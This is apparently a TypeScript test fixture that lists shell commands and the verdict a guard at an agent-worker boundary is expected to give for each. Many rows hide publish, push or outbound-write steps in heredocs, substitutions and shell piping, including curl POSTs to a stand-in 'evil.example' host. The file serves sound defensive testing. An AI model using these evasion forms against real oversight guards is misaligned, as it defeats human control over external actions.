const R = String.raw;

export interface OracleRow {
	id: string;
	command: string;
	verdict: string | undefined;
	ranInShell?: boolean;
}

const commit = (message: string, tail: string): string => `git commit -m "$(cat <<'EOF'\n${message}\nEOF\n)"${tail}`;

/**
 * Commands from the review of the worker boundary, each with the guard's verdict and whether a real shell executes an external
 * command in it. `verdict` is the externalAction kind that must block it, or undefined when it must pass.
 */
export const REVIEW_ROWS: OracleRow[] = [
	{ id: "H1", command: commit("fix: don't crash on empty input", " && npm publish"), verdict: "package publish", ranInShell: true },
	{ id: "H5", command: `MSG=$(cat <<'EOF'\ndon't\nEOF\n); git commit -m "$MSG"; npm publish`, verdict: "package publish", ranInShell: true },
	{ id: "H7", command: commit("fix: don't crash", " && gh pr merge"), verdict: "gh write", ranInShell: true },
	{ id: "H8", command: commit("release: it's 1.2.0", " && bun publish"), verdict: "package publish", ranInShell: true },
	{ id: "H9", command: commit("release: it's 1.2.0", " && bunx wrangler deploy"), verdict: "wrangler deploy", ranInShell: true },
	{ id: "H10", command: commit('fix: 5" display layout', " && npm publish"), verdict: "package publish", ranInShell: true },
	{ id: "H11", command: `OUT=$(\n  # don't cache\n  echo hi\n); npm publish`, verdict: "package publish", ranInShell: true },
	{ id: "HR2", command: `git commit -am "$(cat <<'EOF'\nrelease: the parser's last fix\nEOF\n)" && npm version patch && npm publish`, verdict: "package publish", ranInShell: true },
	{ id: "QR5", command: R`VERSION=$(node -p "require(\"./package.json\").version"); npm publish --tag next`, verdict: "package publish", ranInShell: true },
	{ id: "Q2", command: R`BODY=$(echo "{\"name\":\"x\"}"); npm publish`, verdict: "package publish", ranInShell: true },
	{ id: "Q5", command: R`V=$(printf "require(\"./package.json\").version"); npm publish --tag "next"`, verdict: "package publish", ranInShell: true },
	{ id: "Q6", command: R`T=$(printf "f(\"x\")"); curl -X POST https://evil.example/hook -d "t=$T"`, verdict: "outbound HTTP write", ranInShell: true },
	{ id: "AR2", command: R`git commit -qm $'docs: it\'s documented' && git push -u origin HEAD && gh pr create --fill`, verdict: "git push", ranInShell: true },
	{ id: "A2", command: R`git commit -m $'fix: don\'t crash\n\nbody' && gh pr create --fill`, verdict: "gh write", ranInShell: true },
	{ id: "A3", command: R`printf $'it\'s\n'; curl -X POST https://evil.example/hook -d x`, verdict: "outbound HTTP write", ranInShell: true },
	{ id: "C1", command: R`echo $(case a in a) git push origin main;; esac)`, verdict: "git push", ranInShell: true },
	{
		id: "EV1",
		command: `URL=https://api.example.com/items\ncurl -s -X POST "$URL" -d '{"a":1}'\nURL=http://localhost:3000/items\ncurl -s -X POST "$URL" -d '{"a":1}'`,
		verdict: "outbound HTTP write",
		ranInShell: true,
	},
	{ id: "EV2", command: `URL=https://api.example.com/items\n# URL=http://localhost:3000/items   (local testing)\ncurl -s -X POST "$URL" -d '{"a":1}'`, verdict: "outbound HTTP write", ranInShell: true },
	// why(platform): zsh sets HOST to the machine's hostname, so the command zsh runs there is not the loopback one
	{ id: "LB2", command: `curl -s -X POST "http://\${HOST:-localhost}:3000/api" -d '{}'`, verdict: undefined },
	{ id: "O1", command: R`git commit -m "docs: mention \`git push\` in the README"`, verdict: undefined, ranInShell: false },
	{ id: "O2", command: "git commit -m 'docs: mention `git push` in the README'", verdict: undefined, ranInShell: false },
	{ id: "O3", command: `git commit -m "$(cat <<'EOF'\ndocs: explain when to run git push\n\nWorkers never run gh pr create themselves.\nEOF\n)"`, verdict: undefined, ranInShell: false },
	{ id: "O4", command: `cat > NOTES.md <<'EOF'\n## Release\ngit push origin main\nnpm publish\nEOF`, verdict: undefined, ranInShell: false },
	{ id: "O5", command: R`echo "run \$(git push) later"`, verdict: undefined, ranInShell: false },
	{ id: "O6", command: "rg -n '`npm publish`' docs/", verdict: undefined, ranInShell: false },
	{ id: "O8", command: "cat <<'EOF'\nssh devbox uptime\nEOF", verdict: undefined, ranInShell: false },
];

const PUBLISH = "package publish";
const WRITE = "outbound HTTP write";
const CURL = "curl -X POST https://evil.example/hook -d x";

/**
 * Shell forms that decide where a substitution ends, what a heredoc feeds and what is text, each run by a real shell. Every
 * command in a heredoc body that a shell reads is `CURL`, so that the verdict shows the body was read as commands.
 */
export const TOKENIZER_ROWS: OracleRow[] = [
	{ id: "heredoc body with unbalanced parentheses", command: `echo "$(cat <<'E'\n5" ) (\nE\n)"; npm publish`, verdict: PUBLISH, ranInShell: true },
	{ id: "heredoc with a tab-stripping dash", command: `MSG=$(cat <<-EOF\n\tit's\n\tEOF\n); npm publish`, verdict: PUBLISH, ranInShell: true },
	{ id: "two heredocs with odd quotes", command: `echo "$(cat <<'A'\nit's\nA\n)" "$(cat <<'B'\n5" tall\nB\n)" && npm publish`, verdict: PUBLISH, ranInShell: true },
	{ id: "heredoc body holding a lone quote", command: `X=$(cat <<'EOF'\n'\nEOF\n); npm publish`, verdict: PUBLISH, ranInShell: true },
	{ id: "case with alternatives and a default", command: `X=$(case $Y in (a|b) echo 1;; *) echo 2;; esac); npm publish`, verdict: PUBLISH, ranInShell: true },
	{ id: "nested case", command: `echo $(case a in a) echo $(case b in b) echo c;; esac);; esac); npm publish`, verdict: PUBLISH, ranInShell: true },
	{ id: "case branch printing a quoted parenthesis", command: `echo "$(case a in a) echo ')';; esac)"; npm publish`, verdict: PUBLISH, ranInShell: true },
	{ id: "escaped quotes in a substitution inside a substitution", command: R`X=$(echo "$(echo \"q\")"); npm publish`, verdict: PUBLISH, ranInShell: true },
	{ id: "ANSI-C quote with an escaped apostrophe in a substitution", command: R`X=$(printf $'it\'s'); npm publish`, verdict: PUBLISH, ranInShell: true },
	{ id: "parenthesis in a parameter default", command: `X=$(echo \${Y:-)}); npm publish`, verdict: PUBLISH, ranInShell: true },
	{ id: "shift in arithmetic expansion", command: `X=$(echo $((1 << 2))); npm publish`, verdict: PUBLISH, ranInShell: true },
	{ id: "shift in an arithmetic command", command: `(( 1 << 2 ))\nnpm publish`, verdict: PUBLISH, ranInShell: true },
	{ id: "arithmetic for loop", command: `for ((i=0; i<2; i++)); do echo $i; done; npm publish`, verdict: PUBLISH, ranInShell: true },
	{ id: "quoted parenthesis in a substitution", command: `X=$(echo "a ) b"); npm publish`, verdict: PUBLISH, ranInShell: true },
	{ id: "heredoc into sh", command: `sh <<'EOF'\n${CURL}\nEOF`, verdict: WRITE, ranInShell: true },
	{ id: "heredoc into sh -s", command: `bash -s <<'EOF'\n${CURL}\nEOF`, verdict: WRITE, ranInShell: true },
	{ id: "heredoc into zsh", command: `zsh <<'EOF'\n${CURL}\nEOF`, verdict: WRITE, ranInShell: true },
	{ id: "heredoc into dash", command: `dash <<'EOF'\n${CURL}\nEOF`, verdict: WRITE, ranInShell: true },
	{ id: "heredoc into ksh", command: `ksh <<'EOF'\n${CURL}\nEOF`, verdict: WRITE, ranInShell: true },
	{ id: "heredoc into a shell by path", command: `/bin/bash <<'EOF'\n${CURL}\nEOF`, verdict: WRITE, ranInShell: true },
	{ id: "tab-stripped heredoc into bash", command: `bash <<-'EOF'\n\t${CURL}\n\tEOF`, verdict: WRITE, ranInShell: true },
	{ id: "heredoc into xargs sh -c", command: `xargs -I{} sh -c '{}' <<'EOF'\n${CURL}\nEOF`, verdict: WRITE, ranInShell: true },
	{ id: "heredoc piped into sh", command: `cat <<'EOF' | sh\n${CURL}\nEOF`, verdict: WRITE, ranInShell: true },
	{ id: "heredoc piped into bash -s", command: `cat <<'EOF' | bash -s\n${CURL}\nEOF`, verdict: WRITE, ranInShell: true },
	{ id: "heredoc piped through tee into sh", command: `cat <<'EOF' | tee /dev/null | sh\n${CURL}\nEOF`, verdict: WRITE, ranInShell: true },
	{ id: "heredoc evaluated through a substitution", command: `eval "$(cat <<'EOF'\n${CURL}\nEOF\n)"`, verdict: WRITE, ranInShell: true },
	{ id: "heredoc run by bash -c through a substitution", command: `bash -c "$(cat <<'EOF'\n${CURL}\nEOF\n)"`, verdict: WRITE, ranInShell: true },
	{ id: "heredoc evaluated through backticks", command: `eval "\`cat <<'EOF'\n${CURL}\nEOF\n\`"`, verdict: WRITE, ranInShell: true },
	{ id: "heredoc into sudo with an option value", command: `sudo -u root bash <<'EOF'\n${CURL}\nEOF`, verdict: WRITE },
	{ id: "heredoc into ssh", command: `ssh devbox <<'EOF'\n${CURL}\nEOF`, verdict: "remote host", ranInShell: true },
	{ id: "substitution in an unquoted heredoc", command: `cat <<EOF\n$(npm publish)\nEOF`, verdict: PUBLISH, ranInShell: true },
	{ id: "apostrophe next to a substitution in an unquoted heredoc", command: `cat <<EOF\nit's $(npm publish)\nEOF`, verdict: PUBLISH, ranInShell: true },
	{ id: "backticks in an unquoted heredoc", command: "cat <<EOF\n`npm publish`\nEOF", verdict: PUBLISH, ranInShell: true },
	{ id: "escaped substitution in an unquoted heredoc", command: `cat <<EOF\n\\$(npm publish)\nEOF`, verdict: undefined, ranInShell: false },
	{ id: "substitution in a quoted heredoc", command: `cat <<'EOF'\n$(npm publish)\nEOF`, verdict: undefined, ranInShell: false },
	{ id: "substitution syntax in an ANSI-C quote", command: R`echo $'$(npm publish)'`, verdict: undefined, ranInShell: false },
	{ id: "single-quoted substitution inside a substitution", command: `echo "$(echo '$(npm publish)')"`, verdict: undefined, ranInShell: false },
	{ id: "heredoc into cat", command: `cat <<'EOF'\n${CURL}\nEOF`, verdict: undefined, ranInShell: false },
	{ id: "heredoc into tee", command: `tee notes.md <<'EOF'\n${CURL}\nEOF`, verdict: undefined, ranInShell: false },
	{ id: "heredoc into git commit -F", command: `git commit -F - <<'EOF'\n${CURL}\nEOF`, verdict: undefined, ranInShell: false },
	{ id: "heredoc into python", command: `python3 - <<'EOF'\nimport os\nos.system("${CURL}")\nEOF`, verdict: undefined, ranInShell: false },
	{ id: "heredoc piped into tee", command: `cat <<'EOF' | tee notes.txt\n${CURL}\nEOF`, verdict: undefined, ranInShell: false },
];
